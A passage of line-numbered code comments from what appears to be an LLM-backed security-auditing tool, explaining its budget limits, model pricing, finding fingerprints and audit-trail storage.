// ---------------------------------------------------------------------------
```

**Line 30** 

```
// Reading a payload and returning findings is safe to expose; running commands
```

**Line 31** 

```
// on the host is not. Those are separate capabilities and get separate gates:
```

**Line 32** 

```
// analysis routes open up under PUBLIC_DEMO, /api/execute never does.
```

**Line 35** 

```
// Anonymous analysis spends real money on every request, so public traffic is
```

**Line 36** 

```
// bounded by an actual dollar budget rather than a request count: cost per
```

**Line 37** 

```
// audit varies with payload size, so "N requests" is not a spend limit.
```

**Line 40** 

```
// ---------------------------------------------------------------------------
```

**Line 41** 

```
// 1.2.2  Payload ceilings (characters of input accepted)
```

**Line 42** 

```
// ---------------------------------------------------------------------------
```

**Line 45** 

```
// The operator ceiling. Multi-megabyte source files are a real input for a
```

**Line 46** 

```
// production audit (a minified bundle or a vendored dependency is easily past
```

**Line 47** 

```
// half a megabyte), so this is tunable and defaults high. It is a guard rail,
```

**Line 48** 

```
// not the spend limit: what an operator's audit actually costs is bounded by
```

**Line 49** 

```
// the budget governor (6.2), and a larger file simply costs more tokens. Public
```

**Line 50** 

```
// traffic stays on the much smaller PUBLIC_MAX_PAYLOAD above.
```

**Line 53** 

```
// The raw HTTP body ceiling for JSON requests, in BYTES - the wall express.json
```

**Line 54** 

```
// enforces before any route runs. It has to sit ABOVE the character cap, not at
```

**Line 55** 

```
// it: one character can be up to four UTF-8 bytes and JSON string escaping
```

**Line 56** 

```
// inflates further, so a body carrying MAX_PAYLOAD characters can weigh well
```

**Line 57** 

```
// more than MAX_PAYLOAD bytes. If the parser wall were at the char cap, a
```

**Line 58** 

```
// legitimate max-size file would be refused with a generic "request entity too
```

**Line 59** 

```
// large" before the audit route could return its friendlier, specific
```

**Line 60** 

```
// "exceeds the N character limit" message. The default gives that headroom and
```

**Line 61** 

```
// scales with MAX_PAYLOAD; a hardened public demo can pin it lower via env to
```

**Line 62** 

```
// shrink the pre-auth parse surface. The batch route (7.x) posts several files
```

**Line 63** 

```
// in one body, so a server built for large batches raises this further.
```

**Line 69** 

```
// ---------------------------------------------------------------------------
```

**Line 70** 

```
// 1.2.3  Output ceilings (tokens of report generated)
```

**Line 71** 

```
// ---------------------------------------------------------------------------
```

**Line 74** 

```
// A large payload with many findings can genuinely need a long report, and the
```

**Line 75** 

```
// providers differ a lot in what they allow - Qwen accepts roughly 64k output
```

**Line 76** 

```
// tokens against a ~1M context, well above this default.
```

**Line 79** 

```
// ---------------------------------------------------------------------------
```

**Line 80** 

```
// 1.2.4  Dollar budgets
```

**Line 81** 

```
// ---------------------------------------------------------------------------
```

**Line 82** 

```
// Ceiling on what one "audit all" run may cost. Auditing a folder is one call
```

**Line 83** 

```
// per file, so a careless batch is the easiest way to spend real money here -
```

**Line 84** 

```
// the run stops before crossing this rather than after.
```

**Line 87** 

```
// The hard monthly ceiling across everything - demo and operator alike, since
```

**Line 88** 

```
// it is one API bill regardless of who triggered the call. Enforced by the
```

**Line 89** 

```
// governor in 6.2.
```

**Line 92** 

```
// ---------------------------------------------------------------------------
```

**Line 93** 

```
// 1.2.5  Rate limits - [requests, window in ms]
```

**Line 94** 

```
// ---------------------------------------------------------------------------
```

**Line 96** 

```
// The audit limit is the ANONYMOUS ceiling: it stops a stranger hammering the
```

**Line 97** 

```
// API, and a signed-in operator is exempt from it (they are not the abuse
```

**Line 98** 

```
// case, and their real cost is bounded by the budget governor 6.2, not by a
```

**Line 99** 

```
// request count). The default of 10/min was too low for an operator running a
```

**Line 100** 

```
// batch - "Stopped after 10 files" - which is exactly why the exemption
```

**Line 101** 

```
// exists. Tune the anonymous number for a production demo via env.
```

## src/server/01-config/models.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  1.3  MODELS - names, regions, and what each one costs
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Resolves which model names are valid for the configured region, and holds
 *    the price table used to estimate and record spend.
 *
 *  WHY REGION MATTERS
 *    Alibaba Model Studio's US (Virginia) region requires "-us" suffixed model
 *    names; the unsuffixed names only resolve on the other endpoints. Deriving
 *    the suffix from the base URL means picking a region is ONE setting rather
 *    than three, and avoids a confusing "model not found".
 *
 *    This was a real bug: PUBLIC_MODEL and AUDIT_MODEL derived the suffix but
 *    the ladder did not, so on the US endpoint every operator audit asked for
 *    a name the region could not resolve - while the demo model, and the
 *    preflight that tests it, stayed correct. withRegion() now applies the
 *    same rule everywhere.
 *
 *  ===========================================================================
 *  HOW TO CHANGE WHICH MODEL RUNS - START HERE
 *  ===========================================================================
 *
 *  MOST CHANGES NEED NO CODE AT ALL. Edit .env and restart:
 *
 *      AI_PROVIDER=anthropic          which vendor is primary
 *      AUDIT_MODEL=claude-sonnet-4-6  what a logged-in operator gets
 *      PUBLIC_MODEL=claude-haiku-4-5  what an anonymous visitor gets
 *      MODEL_LADDER=...               see 6.1 for the escalation rule
 *
 *  Leave any of them BLANK to use the defaults in 1.3.2 below. Blank means
 *  absent here, deliberately: see envStr in 1.1 for the bug that taught us.
 *
 *  ACCURACY IS A PROPERTY OF WHICH MODEL YOU PICK HERE.
 *    AUDIT_MODEL is the single biggest lever on precision. On the 100-case
 *    corpus, qwen-flash (the cheapest tier) measured ~54% precision / ~87%
 *    recall - a raw model on a hard, half-clean corpus is about a coin flip,
 *    which is WHY Sentinel wraps it with deterministic detectors and the
 *    calibrated risk ranking rather than trusting it. A stronger AUDIT_MODEL
 *    (qwen-plus, qwen-max, or a Claude model) raises precision and stops the
 *    malformed-JSON fallbacks a small model produces. It costs more per audit,
 *    the trade the ladder (6.1) exists to manage.
 *
 *    After changing AUDIT_MODEL, RE-MEASURE - the number is not portable
 *    between models: `npm run evaluate -- --model`. The precision it prints is
 *    the honest new figure, and DETECTOR_EVIDENCE (src/lib/risk.ts) should be
 *    updated from it so the ranking uses what this model actually scores, not
 *    what the last one did.
 *
 *  ---------------------------------------------------------------------
 *  ADDING A MODEL THIS FILE HAS NEVER HEARD OF
 *  ---------------------------------------------------------------------
 *  Two steps, and only the second one is easy to forget:
 *
 *    1. Put its name in AUDIT_MODEL or PUBLIC_MODEL in .env.
 *
 *    2. ADD IT TO THE PRICING TABLE in 1.3.3. If you skip this it still
 *       runs, but it is priced at FALLBACK_RATE, which is deliberately the
 *       most expensive rate in the table. Your budget will then be consumed
 *       several times faster than the real cost, and audits will start being
 *       refused for a ceiling you have not actually reached.
 *
 *       That is the safe direction to be wrong in - an untabulated model
 *       must never UNDER-charge a budget - but it is still wrong, so add the
 *       real numbers. Prices are USD per MILLION tokens, from the vendor's
 *       own pricing page.
 *
 *  ---------------------------------------------------------------------
 *  SWITCHING TO A PROVIDER THIS CODE DOES NOT KNOW
 *  ---------------------------------------------------------------------
 *  Anything speaking the OpenAI wire format - Ollama, LM Studio, vLLM,
 *  OpenRouter, DeepSeek, Together - works through the existing Qwen path,
 *  because that path IS an OpenAI-compatible client. Point it somewhere else:
 *
 *      AI_PROVIDER=qwen
 *      QWEN_BASE_URL=http://localhost:11434/v1     Ollama on this machine
 *      QWEN_API_KEY=ollama                         any non-empty string
 *      AUDIT_MODEL=qwen2.5-coder:14b               whatever `ollama list` says
 *
 *  Then add that model to PRICING with input 0 and output 0 if it is running
 *  locally, since local inference costs no money and a budget that charges
 *  for it will refuse audits for no reason.
 *
 *  A provider that does NOT speak the OpenAI format (Gemini, Bedrock) needs
 *  a new client in 6.4 and a dispatch arm in 6.5. That is a real change, not
 *  a setting.
 *
 *  ---------------------------------------------------------------------
 *  WHY providerFor() DISPATCHES ON THE MODEL NAME, NOT ON AI_PROVIDER
 *  ---------------------------------------------------------------------
 *  Because the ladder (6.1) can escalate across vendors within one session,
 *  so a single global setting cannot answer "who serves THIS call".
 *
 *  The names in OPENAI_COMPATIBLE_PREFIXES (1.1) go to the OpenAI-compatible
 *  client - today "qwen" and "deepseek" - and everything else goes to
 *  Anthropic. If you point QWEN_BASE_URL at Ollama and your model is not
 *  called one of those, ADD ITS PREFIX TO THAT LIST. Renaming the model to
 *  start with "qwen" also works and is worse: it makes every log line and
 *  every stored finding claim a vendor that did not serve it.
 *
 *  EDIT THIS FILE WHEN
 *    - a provider changes its prices (PRICING, 1.3.3)
 *    - you add a model (add it to PRICING, or it prices at FALLBACK_RATE)
 *    - you change what a role gets by default (MODEL_DEFAULTS, 1.3.2)
 */
```

**Line 111** 

```
// ---------------------------------------------------------------------------
```

**Line 112** 

```
// 1.3.1  Region, and the suffix it implies
```

**Line 113** 

```
// ---------------------------------------------------------------------------
```

**Line 114** 

```
/**
 * A FUNCTION, not a constant, and the reason is a bug this codebase has now
 * produced three times.
 *
 * As a module-level const, this froze the moment 01-config was first imported
 * - which is nearly the first thing that happens. An end-to-end test that
 * pointed QWEN_BASE_URL at a mock provider in its setup got a client aimed at
 * the REAL Alibaba endpoint, and failed with a 403 from a host it had never
 * meant to contact.
 *
 * The same shape as hasQwenKey (1.1) and the eager provider clients (6.4):
 * READ CONFIGURATION WHEN SOMEONE ASKS, NOT WHEN THE FILE LOADS. Import-time
 * work looks harmless in production, where nothing changes after startup, and
 * it is exactly what makes a module impossible to test.
 */
```

**Line 140** 

```
/** Apply the region suffix to a Qwen model name that is missing it. */
```

**Line 144** 

```
// ONLY qwen-* NAMES TAKE THE SUFFIX, and this is narrower than
```

**Line 145** 

```
// providerFor() on purpose.
```

**Line 146** 

```
//
```

**Line 147** 

```
//   "-us" is an Alibaba naming convention for THEIR OWN Qwen models. Other
```

**Line 148** 

```
//   models served from the same endpoint - DeepSeek among them - are not
```

**Line 149** 

```
//   named that way, so applying the rule by provider rather than by name
```

**Line 150** 

```
//   would turn a working "deepseek-v3" into a "deepseek-v3-us" that
```

**Line 151** 

```
//   resolves nowhere.
```

**Line 152** 

```
//
```

**Line 153** 

```
//   providerFor() answers "who serves this". That is a different question
```

**Line 154** 

```
//   from "is this name spelled the way Alibaba spells its own models", and
```

**Line 155** 

```
//   conflating them is how the suffix bug in the header happened the first
```

**Line 156** 

```
//   three times.
```

**Line 162** 

```
// ---------------------------------------------------------------------------
```

**Line 163** 

```
// 1.3.2  Default model per role
```

**Line 164** 

```
// ---------------------------------------------------------------------------
```

**Line 165** 

```
// Public visitors get a cheaper model - a demo needs to show the report format
```

**Line 166** 

```
// and the UI, not the deepest possible analysis.
```

**Line 175** 

```
// An unrecognised AI_PROVIDER falls back to qwen's defaults rather than
```

**Line 176** 

```
// crashing here on `undefined.public`. That is not tolerance for a bad
```

**Line 177** 

```
// setting - validateEnvironment() (1.1) still refuses to start and names it.
```

**Line 178** 

```
// It is so the operator sees THAT message instead of a TypeError thrown from
```

**Line 179** 

```
// this line while the module was being imported. Same lesson as the lazy
```

**Line 180** 

```
// Supabase client (5.1): a module should not be able to kill the process just
```

**Line 181** 

```
// by being loaded.
```

**Line 184** 

```
// envStr, not `?? default`: a BLANK PUBLIC_MODEL in .env is "" - defined, so
```

**Line 185** 

```
// ?? keeps it - and the server then asks the provider for a model named "".
```

**Line 186** 

```
// .env.example documents leaving these blank, so the documented usage was the
```

**Line 187** 

```
// way to break it. See the helper's own comment in 1.1.
```

**Line 191** 

```
// ---------------------------------------------------------------------------
```

**Line 192** 

```
// 1.3.3  Prices, in USD per million tokens
```

**Line 193** 

```
// ---------------------------------------------------------------------------
```

**Line 194** 

```
// Used to keep spend inside its budgets - it tracks closely enough to cap, but
```

**Line 195** 

```
// it is not billing. An unknown model prices at FALLBACK_RATE, which is
```

**Line 196** 

```
// deliberately HIGH: an untabulated model must never under-charge a budget.
```

**Line 198** 

```
// Anthropic
```

**Line 202** 

```
// Qwen (Alibaba Model Studio), International (Singapore) endpoint rates.
```

**Line 203** 

```
// The Beijing endpoint is cheaper still; these are the safe default.
```

**Line 207** 

```
// The US (Virginia) region's equivalents.
```

**Line 212** 

```
// -------------------------------------------------------------------
```

**Line 213** 

```
// DeepSeek, served from the same Model Studio endpoint as Qwen.
```

**Line 214** 

```
// -------------------------------------------------------------------
```

**Line 215** 

```
// Alibaba Model Studio, International deployment. These are ALIBABA'S
```

**Line 216** 

```
// RESALE RATES, not DeepSeek's own API rates - the two differ, and billing
```

**Line 217** 

```
// here comes from Alibaba.
```

**Line 221** 

```
// -------------------------------------------------------------------
```

**Line 222** 

```
// Local models served by Ollama / LM Studio / llama.cpp. Priced at ZERO
```

**Line 223** 

```
// because local inference costs no money - the electricity is real but it
```

**Line 224** 

```
// is not a per-token API charge, and the budget governor meters API spend.
```

**Line 225** 

```
// The provider is still the OpenAI-compatible client (a qwen-prefixed name,
```

**Line 226** 

```
// 1.1), pointed at a local base URL. Add the exact `ollama list` name here.
```

**Line 227** 

```
// -------------------------------------------------------------------
```

**Line 233** 

```
// THE DATED SNAPSHOTS ARE PRICED AT DOUBLE, ON PURPOSE.
```

**Line 234** 

```
//
```

**Line 235** 

```
//   Model Studio moved these to peak/off-peak pricing on 2026-08-17, and
```

**Line 236** 

```
//   the peak rate could not be confirmed from a first-party page. Where a
```

**Line 237** 

```
//   published peak/off-peak pair was visible for these models elsewhere,
```

**Line 238** 

```
//   peak was twice off-peak, so double the base rate is the assumption.
```

**Line 239** 

```
//
```

**Line 240** 

```
//   IT ERRS HIGH DELIBERATELY. The invariant for this table is that it must
```

**Line 241** 

```
//   never UNDER-charge: under-charging spends real money past a ceiling
```

**Line 242** 

```
//   that was promised, while over-charging only refuses audits early, which
```

**Line 243** 

```
//   is visible and recoverable. Guessing low here would break the one
```

**Line 244** 

```
//   promise the budget makes.
```

**Line 245** 

```
//
```

**Line 246** 

```
//   CONFIRM THESE IN YOUR OWN CONSOLE and correct them. Billing is per
```

**Line 247** 

```
//   account and per region, and a rate read off somebody else's page is
```

**Line 248** 

```
//   evidence, not proof.
```

**Line 252** 

```
// deepseek-v3.2 IS DELIBERATELY ABSENT. The account can call it, but no
```

**Line 253** 

```
// rate for it was confirmed, and an invented number here is worse than no
```

**Line 254** 

```
// number: the fallback over-charges visibly and the banner says so, while
```

**Line 255** 

```
// a made-up rate is silently wrong in whichever direction it happens to
```

**Line 256** 

```
// be. Add it when you have read the figure, not before.
```

**Line 261** 

```
/** The rate for a model, never undefined - unknown models price high. */
```

## src/server/02-data/fingerprint.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  2.6  FINGERPRINT - deciding when two findings are the same problem
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Turns a finding into a stable 32-byte identity, so the same problem seen
 *    on Monday and again on Friday is recognised as one issue rather than two
 *    unrelated sightings.
 *
 *  RESUME(multi-tenant-identity) PARKED
 *    THE FINGERPRINT CONTAINS NOTHING ABOUT WHO OWNS THE CODE. That is
 *    correct for one operator and wrong the moment there are two: the same
 *    vulnerable line in two people's repositories produces one identity, so
 *    one of them dismissing it silently hides it from the other.
 *
 *    This is the single reason multi-tenancy is not built. Closing it means
 *    a tenant dimension in the hash here AND in uq_weakness_identity_fp
 *    (migration 180), which changes every stored fingerprint - so it needs a
 *    migration that recomputes them, not a column default.
 *
 *    See docs/design-notes/multi-tenancy.md before starting. Do not add the
 *    tenant column alone and assume it is done.
 *
 *  WHY THIS IS THE HARDEST SMALL PROBLEM IN THE SYSTEM
 *    The whole value of a security tool's history depends on getting this
 *    right, and it can fail in two opposite directions:
 *
 *      TOO STRICT   include something that changes for innocent reasons - a
 *                   line number, the model's wording - and every re-audit
 *                   invents new issues. The queue fills with duplicates, and
 *                   marking one as a false positive achieves nothing because
 *                   tomorrow's is a different row.
 *
 *      TOO LOOSE    exclude too much and two genuinely different problems
 *                   collapse into one. Dismissing a false positive silently
 *                   hides a real vulnerability that happened to share a
 *                   category and a file. This is the dangerous direction:
 *                   the first is annoying, the second loses findings.
 *
 *    So the rule is: fingerprint on WHAT IS WRONG and WHERE, and nothing that
 *    describes HOW IT WAS DESCRIBED.
 *
 *  WHAT IS IN, AND WHY
 *    category       what kind of problem. Changes only if it is a different
 *                   kind of problem.
 *    source label   which file. The same flaw in two files is two problems
 *                   to fix, in two pull requests, by possibly two people.
 *    offending code the actual vulnerable expression, normalised. This is
 *                   the real identity: it is the thing that has to change.
 *
 *  WHAT IS OUT, AND WHY EACH ONE MATTERS
 *    summary        the model's prose. It rewords itself between runs at the
 *                   same temperature. Including it would mean a re-audit
 *                   almost never matches, which defeats the entire feature.
 *    remedy         same, more so.
 *    line numbers   adding an import at the top of a file moves every line
 *                   below it. Nothing about the vulnerability changed, but
 *                   every fingerprint in the file would.
 *    gravity        the model is not perfectly consistent about HIGH versus
 *                   CRITICAL for the same finding. It is worth recording and
 *                   it is not part of identity.
 *    inspection id  the point is to span inspections.
 */
```

**Line 67** 

```
/**
 * Normalise a fragment of code so that cosmetic edits do not change identity.
 *
 * The transformations, and the reason for each:
 *
 *   collapse whitespace   a reformat, a re-indent, or Prettier deciding to
 *                         break a line differently is not a new vulnerability
 *   strip quote style     'x' and "x" are the same string, and a linter
 *                         rewrites one to the other across a whole codebase
 *   lowercase             covers keyword and identifier casing edits
 *
 * DELIBERATELY NOT DONE: renaming variables is not normalised away. If
 * `userId` becomes `id`, the fingerprint changes and the issue is reported as
 * new. That is the correct failure: recognising a rename properly needs a
 * parser and an AST, and guessing at it in a regex would risk merging two
 * different expressions - the dangerous direction described above.
 */
```

**Line 90** 

```
// COLLAPSING RUNS OF WHITESPACE IS NOT ENOUGH, AND A TEST CAUGHT IT.
```

**Line 91** 

```
//   The first version stopped at the line above, which turns
```

**Line 92** 

```
//
```

**Line 93** 

```
//       db.query(\n    "..." + id\n)   into   db.query( "..." + id )
```

**Line 94** 

```
//
```

**Line 95** 

```
//   while the single-line form of the same call is
```

**Line 96** 

```
//
```

**Line 97** 

```
//       db.query("..." + id)
```

**Line 98** 

```
//
```

**Line 99** 

```
//   One has a space after the parenthesis and the other does not, so
```

**Line 100** 

```
//   the two fingerprints differed and reformatting a file would have
```

**Line 101** 

```
//   reported every finding in it as brand new. That is the exact
```

**Line 102** 

```
//   failure this function exists to prevent.
```

**Line 103** 

```
//
```

**Line 104** 

```
//   Removing whitespace only where it sits against punctuation fixes
```

**Line 105** 

```
//   it without gluing identifiers together: `const x` keeps its space
```

**Line 106** 

```
//   and stays distinct from `constx`.
```

**Line 113** 

```
/**
 * Normalise a file path.
 *
 * Absolute paths are cut back to something stable: the same repository
 * checked out at /home/mark/sentinel and at /app inside a container is the
 * same file, and a fingerprint that disagreed would report every finding as
 * new the first time an audit ran in Docker.
 */
```

**Line 127** 

```
// GREEDY, AND THE FIRST VERSION WAS LAZY, WHICH WAS WRONG.
```

**Line 128** 

```
//   `.*?` takes the FIRST marker it can reach, so /app/src/config.ts
```

**Line 129** 

```
//   matched on "app" - the container's working directory - and
```

**Line 130** 

```
//   normalised to "app/src/config.ts", while the same file at
```

**Line 131** 

```
//   /home/mark/sentinel/src/config.ts normalised to "src/config.ts".
```

**Line 132** 

```
//   The first audit run inside Docker would have reported every
```

**Line 133** 

```
//   existing finding as new.
```

**Line 134** 

```
//
```

**Line 135** 

```
//   `.*` is greedy, so it takes the LAST marker: both forms reduce to
```

**Line 136** 

```
//   src/config.ts, which is the path as the repository sees it.
```

**Line 137** 

```
//, "$1/")
```

**Line 147** 

```
/** Falls back to the summary ONLY when there is no offending code. */
```

**Line 151** 

```
/**
 * The identity of a finding, as 32 bytes.
 *
 * SHA-256 rather than a shorter hash, and the reason is not cryptographic
 * strength - nobody is attacking a fingerprint. It is collision probability.
 * A 32-bit or 64-bit hash over tens of thousands of findings will eventually
 * collide, and a collision here means two unrelated vulnerabilities silently
 * merge into one row, so dismissing one hides the other. That failure is
 * invisible and unrecoverable, which makes it worth 24 extra bytes.
 *
 * The parts are joined with a separator that cannot occur in any of them, so
 * ("ab", "c") and ("a", "bc") cannot produce the same input. Without it,
 * concatenation alone would make some genuinely different findings identical.
 */
```

**Line 168** 

```
// When the model reports no offending code, there is nothing structural to
```

**Line 169** 

```
// key on, so the summary is the only distinguishing material left. This is
```

**Line 170** 

```
// the weakest case - such a fingerprint is unstable across rewordings - and
```

**Line 171** 

```
// it is used only because the alternative, collapsing every code-less
```

**Line 172** 

```
// finding in a file into one identity, would hide real problems.
```

**Line 185** 

```
/** Hex, for logs and for anything a person has to read or quote. */
```

**Line 190** 

```
/**
 * The short form shown in the interface.
 *
 * Twelve hex characters is 48 bits. That is not enough to be an identity -
 * fingerprintOf returns the full 256 bits and the database keys on all of
 * them - but it is enough for a person to match two rows on a screen, and
 * short enough to sit in a table cell. Git made the same trade with its
 * abbreviated hashes for the same reason.
 */
```

## src/server/02-data/guard-event.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  2.4  THE GUARD EVENT SINK - security events, made durable
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Writes every security event to the guard_event table (migration 080), so
 *    the audit trail survives a restart and is shared by every instance
 *    rather than living in one process's memory.
 *
 *  WHY IT IMPORTS ONLY A TYPE FROM 02-observability
 *    `import type` is erased at compile time. It creates no runtime edge, so
 *    the two layer-2 directories still do not depend on each other at run
 *    time and the layering rule holds exactly as written.
 *
 *    08-app is what connects them, by calling registerSink(guardEventSink).
 *    Composing the pieces is the top layer's job; neither piece knows about
 *    the other.
 *
 *  WHY EVERY FAILURE HERE IS SWALLOWED
 *    A logging failure must never become a request failure. If the database
 *    is unreachable, events still reach the console and the ring buffer - the
 *    trail degrades rather than the service.
 *
 *    That is a deliberate trade with a real cost: events written while the
 *    database was down are lost, not queued. For a capstone that is the right
 *    call; a system with a compliance obligation would spool them to disk and
 *    replay. Naming the limitation is the point of writing it down.
 *
 *  EDIT THIS FILE WHEN
 *    - the guard_event columns change
 *    - events should be batched rather than written one at a time
 */
```

**Line 37** 

```
/**
 * PostgreSQL's inet type rejects anything that is not an address, and a
 * request can legitimately arrive without one - a unix socket, a test, a
 * proxy that stripped the header.
 *
 * Returning null for those is correct: the column is nullable precisely
 * because "no address" is a real state. Passing through a placeholder string
 * would either throw on insert or, worse, record a fake address that someone
 * later investigates.
 */
```

**Line 51** 

```
// ::ffff:1.2.3.4 - IPv4 arriving over an IPv6 socket. inet accepts it.
```

**Line 55** 

```
/** The sink. Registered once, at startup, by 08-app. */
```

**Line 72** 

```
// Console, not siem(). Calling siem() from inside a sink would recurse:
```

**Line 73** 

```
// the failure logs an event, which calls the sink, which fails again.
```

**Line 81** 

```
/**
 * Recent events from the database, newest first.
 *
 * Used by the dashboard route (7.6) when a database is configured, so the
 * view is no longer limited to what this one process happens to remember.
 */
```

**Line 126** 

```
/**
 * WHY THE FILTER IS `$2::text IS NULL OR gravity = $2` RATHER THAN TWO QUERIES
 *   One prepared statement handles both the filtered and unfiltered case, so
 *   there is one query to read, one to maintain, and no chance of the two
 *   drifting apart. The explicit ::text cast is required because PostgreSQL
 *   cannot infer the type of a parameter that only ever appears next to NULL.
 *
 *   It is still a PARAMETER, not string concatenation. A severity filter
 *   arriving from a query string is exactly the shape of input that becomes
 *   an injection when interpolated - and shipping that in a security auditing
 *   tool would be a hard thing to explain.
 */
```

## src/server/02-data/inspection.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  2.5  INSPECTIONS AND WEAKNESSES - the audit trail, as rows
 * ===========================================================================
 *
 *  WHAT CHANGES HERE
 *    An audit stops being a JSON blob returned once and forgotten, and
 *    becomes a row in `inspection` with its findings as rows in `weakness`.
 *
 *    That is the difference between a shoebox of receipts and a spreadsheet.
 *    Both hold the same information; only one can answer a question.
 *
 *  WHAT IT MAKES POSSIBLE, IMMEDIATELY
 *    - history that follows the analyst instead of living in one browser
 *    - "every critical weakness ever found", as one query
 *    - the content-addressed cache: same code, same model, already answered
 *    - severity-first triage, because gravity_order is sortable
 *
 *  WHAT IS DELIBERATELY NOT STORED
 *    The submitted source. Only its SHA-256 digest.
 *
 *    People send their private code to a security tool. Every byte kept is a
 *    byte that can leak, and a digest answers the only question the system
 *    needs to ask of it: have I seen this exact content before?
 *
 *    The one exception is `weakness.offending_code`, a fragment the model
 *    quoted back. That is why the weakness_digest view (migration 120.1)
 *    exists and why most screens read it rather than the table.
 *
 *  EDIT THIS FILE WHEN
 *    - the report shape changes (src/constants.ts is the schema)
 *    - history needs different fields
 */
```

**Line 41** 

```
/** Severity word to sort order. The reason weakness stores both. */
```

**Line 50** 

```
/**
 * Sorting by the severity WORD gives CRITICAL, HIGH, INFO, LOW, MEDIUM -
 * alphabetical order, with INFO above MEDIUM. In a security tool that buries
 * the dangerous findings under the harmless ones, silently, because the sort
 * did exactly what it was asked.
 *
 * An unknown severity maps to INFO rather than to 0. Guessing high would let
 * a malformed model response push itself to the top of every report.
 */
```

**Line 63** 

```
/** Normalise to one of the five the CHECK constraint permits. */
```

**Line 69** 

```
/**
 * Coerce whatever the model said into the one form ck_weakness_cwe permits,
 * or into NULL.
 *
 * WHY THIS FUNCTION EXISTS RATHER THAN TRUSTING THE INSTRUCTION
 *   The prompt asks for "CWE-89". Models comply approximately: "cwe-89",
 *   "CWE 89", "89", "CWE-89: SQL Injection". Every one of those means the
 *   same thing and none of them equals another, so a column holding them raw
 *   could not be grouped, counted, or joined against a labelled corpus - the
 *   exact things the column was added for.
 *
 *   The alternative is a CHECK constraint that rejects them, which would
 *   throw inside recordInspection's transaction and lose the ENTIRE audit
 *   because one finding had a stray colon. Cleaning at the boundary keeps
 *   the guarantee without making a formatting slip destroy real findings.
 *
 *   Anything unrecognisable becomes NULL. Not 'CWE-0' - that means "the
 *   model considered the catalogue and none applied", which is a claim. NULL
 *   means "no usable identifier was given", which is the truth here.
 */
```

**Line 111** 

```
/**
   * What the pipeline did (6.10). Optional: callers without a ledger store
   * an inspection exactly as before, and the absence of steps is then
   * honest - it means nobody recorded any, not that nothing ran.
   */
```

**Line 124** 

```
/**
 * Write the pipeline ledger for one inspection (migration 200).
 *
 * WHY step_no IS THE ARRAY INDEX AND NOT A TIMESTAMP
 *   Steps finish in order and some take under a millisecond, so ordering by
 *   time would put two detectors in an arbitrary order and occasionally a
 *   misleading one. The array is the sequence; it is recorded as such.
 *
 * WHY THE DETAIL IS STRINGIFIED HERE
 *   node-postgres sends a JS object to a jsonb column as a string already,
 *   but doing it explicitly means the shape stored is the shape written,
 *   rather than depending on a driver behaviour that could change.
 */
```

**Line 163** 

```
/**
 * Store one completed inspection and its weaknesses.
 *
 * WHY THIS IS ONE TRANSACTION
 *   An inspection with no weaknesses is indistinguishable from a clean
 *   result. If the inspection row committed and the weakness rows failed,
 *   the system would report "no problems found" for an audit that found
 *   several - the worst possible failure for a security tool, because it is
 *   silent and it is reassuring.
 *
 *   Either the whole report is recorded or none of it is.
 */
```

**Line 211** 

```
// Stored so the cache can reproduce the report EXACTLY. Anything the
```

**Line 212** 

```
// cache cannot reproduce should not be cached.
```

**Line 226** 

```
// Identity BEFORE the sighting, so the sighting can point at it.
```

**Line 250** 

```
// 1-based, and it is the MODEL's order, not a re-sort. Rows in a
```

**Line 251** 

```
// table have no inherent order, so the sequence the model chose is
```

**Line 252** 

```
// information that would otherwise be lost.
```

**Line 264** 

```
// Everything the model produces is 'probable', however sure it
```

**Line 265** 

```
// sounded. Its confidence in itself is not evidence. Only the
```

**Line 266** 

```
// mechanical detectors in 03-detect earn 'certain'.
```

**Line 274** 

```
// THE LEDGER GOES IN THE SAME TRANSACTION, for the reason in this
```

**Line 275** 

```
// function's header: a report that records findings but not what looked
```

**Line 276** 

```
// for them is the reassuring half of the truth.
```

**Line 286** 

```
/** Find or open an engagement by its public reference. */
```

**Line 287** 

```
/**
 * Find or create the identity for a finding, and record that it was seen.
 *
 * WHY THIS IS ONE STATEMENT AND NOT AN IF
 *   The obvious version reads, decides, then writes:
 *
 *       SELECT ... WHERE fingerprint = $1     -- is it known?
 *       if (found) UPDATE ... else INSERT
 *
 *   That is the budget race from migration 110, wearing different clothes.
 *   Two audits of the same file running a millisecond apart both SELECT, both
 *   find nothing, and both INSERT. One of them violates
 *   uq_weakness_identity_fp and the whole transaction dies - so an audit
 *   fails for no reason the user did anything to cause, and it only happens
 *   under concurrency, which is exactly when it is hardest to reproduce.
 *
 *   ON CONFLICT makes the check and the write the same statement. PostgreSQL
 *   resolves the collision internally: the loser of the race does not fail,
 *   it takes the DO UPDATE branch. There is no window between deciding and
 *   acting because there is no separate decision.
 *
 * WHAT THE UPDATE BRANCH DELIBERATELY DOES NOT TOUCH
 *   `triage`. If a person marked this finding as a false positive, seeing it
 *   again does not overrule them - it is still a false positive, and their
 *   decision survives every subsequent audit. Resetting it to 'open' here
 *   would mean the dismiss button silently stops working after the next run,
 *   which is the kind of bug that destroys trust in a tool.
 *
 *   Gravity IS updated: if the model now considers it CRITICAL rather than
 *   HIGH, that is new information about the same problem, not a new problem.
 */
```

**Line 355** 

```
// A reference that looks nothing like a uuid is not worth a round trip, and
```

**Line 356** 

```
// passing it to a uuid column would throw rather than return no rows.
```

**Line 374** 

```
/**
 * Has this exact content already been audited by this exact model?
 *
 * WHY THE MODEL IS PART OF THE KEY
 *   The same code analysed by a small fast model and a large careful one
 *   gives different answers. Serving the cheap one to somebody who asked for
 *   the good one would be quietly wrong.
 *
 * The partial unique index (migration 090) only covers succeeded rows, so a
 * failure can never be served as a cached answer.
 */
```

**Line 429** 

```
/** Findings for one inspection, worst first. */
```

**Line 456** 

```
/**
 * History, newest first, WITHOUT the submitted code fragments.
 *
 * Reads weakness_digest (migration 120.1) rather than the table, so the most
 * sensitive column cannot reach a history screen even by accident. A leak
 * would take deliberately changing this query, not forgetting a column.
 */
```

**Line 531** 

```
/** One full report by its public reference. */
```

**Line 572** 

```
/**
 * Search past findings.
 *
 * WHY websearch_to_tsquery AND NOT plainto_tsquery
 *   plainto_tsquery ANDs every word, so a two-word query silently becomes a
 *   demand that both appear - and a user typing a phrase gets nothing back
 *   with no clue why.
 *
